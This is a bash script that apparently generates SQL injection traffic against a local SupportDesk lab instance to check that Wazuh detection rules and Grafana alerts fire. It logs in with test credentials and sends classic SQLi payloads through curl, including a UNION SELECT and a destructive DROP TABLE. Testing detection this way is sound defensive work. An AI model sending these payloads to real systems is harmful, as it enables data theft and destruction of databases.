#!/usr/bin/env bash
#
# SQL injection probing against the local SupportDesk instance only.
# Linked attack plan: docs/attack-plans/sql-injection.md
#
# It logs in with a real account, then sends a handful of SQLi payloads on the
# two injectable endpoints:
#   - POST /tickets/search  (body: search)       -> Wazuh rule 100011
#   - GET  /tickets?sort=   (query string)       -> Wazuh rule 100010, and a
#                                                    broken payload raises an
#                                                    SQLite error (500) -> 100041
#
# Usage: ./scripts/attack-sql-injection.sh

set -u

BASE="${BASE:-http://localhost:3000}"
EMAIL="${EMAIL:-jdupont@supportdesk.local}"
PASSWORD="${PASSWORD:-User_123}"
JAR="$(mktemp)"
trap 'rm -f "$JAR"' EXIT

echo "SQL injection probing on $BASE (local instance only)"

curl -s -o /dev/null -c "$JAR" \
  --data-urlencode "email=$EMAIL" \
  --data-urlencode "password=$PASSWORD" \
  "$BASE/login"

# Payloads in the search body (rule 100011)
BODY_PAYLOADS=(
  "' OR 1=1 --"
  "' UNION SELECT 1,2,3 --"
  "'; DROP TABLE tickets --"
  "' OR '1'='1"
)
for p in "${BODY_PAYLOADS[@]}"; do
  curl -s -o /dev/null -b "$JAR" \
    --data-urlencode "search=$p" \
    "$BASE/tickets/search"
  echo "  body    -> /tickets/search  : $p"
done

# Payloads in the query string (rule 100010)
QUERY_PAYLOADS=(
  "status=open' OR '1'='1"
  "sort=(SELECT 1 FROM sqlite_master)"
)
for q in "${QUERY_PAYLOADS[@]}"; do
  curl -s -o /dev/null -b "$JAR" -G "$BASE/tickets" --data-urlencode "$q"
  echo "  query   -> /tickets         : $q"
done

# Broken payload on the unquoted ORDER BY column: raises an SQLite error (500 -> rule 100041)
curl -s -o /dev/null -b "$JAR" -G "$BASE/tickets" --data-urlencode "sort=title'"
echo "  broken  -> /tickets?sort     : title'  (expects a 500 / SQL error)"

echo "Done. Check Wazuh (rules 100010, 100011, 100041) and Grafana (5xx errors by route)."
